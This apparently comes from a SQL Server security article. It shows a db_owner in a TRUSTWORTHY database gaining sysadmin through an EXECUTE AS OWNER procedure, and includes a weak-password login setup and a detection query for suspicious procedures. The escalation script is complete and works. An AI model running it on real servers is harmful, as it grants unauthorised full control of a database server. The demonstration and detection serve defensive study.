```
ALTER database AdventureWorks2022 set trustworthy on;
go
create login [appuser] with password = '123456', default_database = AdventureWorksLT2022,
check_policy=off, check_expiration = off;
go
use AdventureWorks2022
go
create user [appuser] for login [appuser]
go
ALTER role db_owner add member [appuser]
go
use master
go
DENY impersonate on login::[sa] to [appuser]
go
use AdventureWorks2022
go
CREATE or alter PROCEDURE dbo.check_context_change_login_to_sysadmin
WITH EXECUTE AS OWNER
AS
BEGIN
SELECT
SUSER_SNAME() AS [database_user],
SYSTEM_USER AS [execute_as_login],
ORIGINAL_LOGIN() AS [original_login]

ALTER SERVER ROLE sysadmin ADD MEMBER appuser
END

--Switch your current session's connection to the new login, [appuser], or open a new query using that login
--and exec AdventureWorks2022.dbo.check_context_change_login_to_sysadmin
```

In SQL Server Management Studio (SSMS), open a new query using the new login, "appuser" and execute this procedure

```sql
Use AdventureWorks2022
go
exec dbo.check_context_change_login_to_sysadmin
```

Check the properties of this login, and you will find that it is now a member of the sysadmin server role.

Search on all procedures or triggers that could be belongs to the attacker, by running the below script:

```
Select o.name, o.type_desc, s.value
from sys.all_sql_modules sq inner join sys.objects o
on sq.object_id = o.object_id
cross apply string_split(sq.definition, CHAR(10))s
where 
s.value like '%EXECUTE%'
or 
s.value like '%LOGIN%'
or 
s.value like '%OWNER%'
or
s.value like '%sp_OA%'
```
